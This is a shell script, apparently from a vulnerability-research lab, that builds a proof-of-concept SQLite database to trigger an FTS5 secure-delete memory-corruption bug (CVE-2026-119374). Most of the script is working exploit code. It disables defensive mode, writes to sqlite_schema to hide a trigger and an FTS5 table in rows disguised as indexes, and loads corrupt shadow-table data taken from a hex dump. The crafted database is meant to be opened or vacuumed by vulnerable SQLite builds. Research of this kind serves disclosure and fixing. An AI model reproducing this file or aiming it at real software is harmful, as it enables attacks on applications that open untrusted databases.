#!/bin/sh
# Build trig1.db: CVE-2026-119374 (fts5DoSecureDelete) reachable through
# VACUUM main INTO + a trigger smuggled in a type='index' sqlite_schema row.
# Needs SQLite 3.53.0 CLI with DBPAGE (for defensive off / writable_schema);
# in the lab: /tmp/apple-353/sqlite3_353_pg (see agents/apple-353/build.sh).
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
SQLITE=${SQLITE353_PG:-/tmp/apple-353/sqlite3_353_pg}
cd "$HERE"
python3 hex2db.py yeonba-fts5corruptB-4.hexdb poc.db
rm -f trig1.db
"$SQLITE" trig1.db >/dev/null <<'SQL'
.dbconfig defensive off
ATTACH 'poc.db' AS src;
CREATE TABLE p_data(id INTEGER PRIMARY KEY, block BLOB);
CREATE TABLE p_idx(segid, term, pgno, PRIMARY KEY(segid, term)) WITHOUT ROWID;
CREATE TABLE p_content(id INTEGER PRIMARY KEY, c0);
CREATE TABLE p_docsize(id INTEGER PRIMARY KEY, sz BLOB);
CREATE TABLE p_config(k PRIMARY KEY, v) WITHOUT ROWID;
INSERT INTO p_data SELECT * FROM src.t_data;
INSERT INTO p_idx SELECT * FROM src.t_idx;
INSERT INTO p_content SELECT * FROM src.t_content;
INSERT INTO p_docsize SELECT * FROM src.t_docsize;
INSERT INTO p_config SELECT * FROM src.t_config;
DETACH src;
CREATE TABLE src(x);
INSERT INTO src VALUES(1);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','vcreate','v',0,'CREATE VIRTUAL TABLE v USING fts5(a,detail=column,prefix=''2 3 4'')');
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('index','tr','src',0,'CREATE TRIGGER tr AFTER INSERT ON src BEGIN INSERT INTO v_data SELECT * FROM p_data; INSERT INTO v_idx SELECT * FROM p_idx; INSERT INTO v_content SELECT * FROM p_content; INSERT INTO v_docsize SELECT * FROM p_docsize; INSERT INTO v_config SELECT * FROM p_config; INSERT INTO v(v, rank) VALUES(''secure-delete'', 1); DELETE FROM v WHERE rowid=1; INSERT INTO v(v) VALUES(''flush''); END');
PRAGMA writable_schema=RESET;
SQL
ls -l trig1.db
sha256sum trig1.db
